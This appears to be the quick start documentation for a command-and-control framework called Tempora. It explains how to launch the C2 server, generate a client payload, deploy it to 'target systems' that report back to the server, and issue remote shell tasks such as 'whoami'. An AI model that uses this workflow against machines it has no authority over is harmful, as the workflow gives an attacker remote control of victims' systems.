# Quick Start Guide

This guide will help you get up and running with Tempora C2 Framework quickly.

## Starting the Server

1. Ensure Redis is running:
```bash
# If using system Redis
sudo systemctl start redis-server

# If using Docker Redis
docker start tempora-redis
```

2. Start the C2 server:
```bash
python src/server.py [IP] [PORT] [INITIAL_PAYLOAD_PATH]
```

Parameters:
- `IP`: Server IP address (default: 0.0.0.0)
- `PORT`: Server port (default: 4444)
- `INITIAL_PAYLOAD_PATH`: Path to initial payload (optional)

3. Start the web interface:
```bash
cd src/frontend
python run.py --port 5001
```

## Deploying Clients

1. Generate a client payload:
```bash
python src/client_generator.py --output client.py
```

2. Deploy the client to target systems:
```bash
python client.py [SERVER_IP] [SERVER_PORT] [INTERVAL]
```

Parameters:
- `SERVER_IP`: IP address of the C2 server
- `SERVER_PORT`: Port of the C2 server
- `INTERVAL`: Status update interval in seconds (default: 5)

## Basic Usage

### Web Interface

1. Access the web interface at `http://localhost:5001`
2. Log in with your credentials
3. Navigate to the Dashboard to view connected clients
4. Use the Client Management section to interact with clients

### Command Line Interface

The admin interface supports the following commands:

```bash
# List all connected clients
list

# Set a client as target
target <client_id>

# Send a command to the targeted client
task <type>:<command>

# Get client information
info <client_id>

# Force disconnect a client
kill <client_id>

# Show command history
history

# Clear the console
clear

# Exit the server
exit
```

## Example Workflow

1. Start the server:
```bash
python src/server.py 0.0.0.0 4444
```

2. Deploy a client:
```bash
python client.py 192.168.1.100 4444
```

3. In the web interface:
   - View the connected client in the Dashboard
   - Select the client to view its details
   - Send commands through the Task Management interface

4. Using the CLI:
```bash
# List clients
list

# Target a specific client
target client_123

# Send a command
task shell:whoami

# View results
info client_123
```

## Next Steps

- [Configuration Guide](../getting-started/configuration.md)
- [Security Features](../security/encryption.md)
- [Advanced Usage](../core-components/server.md) 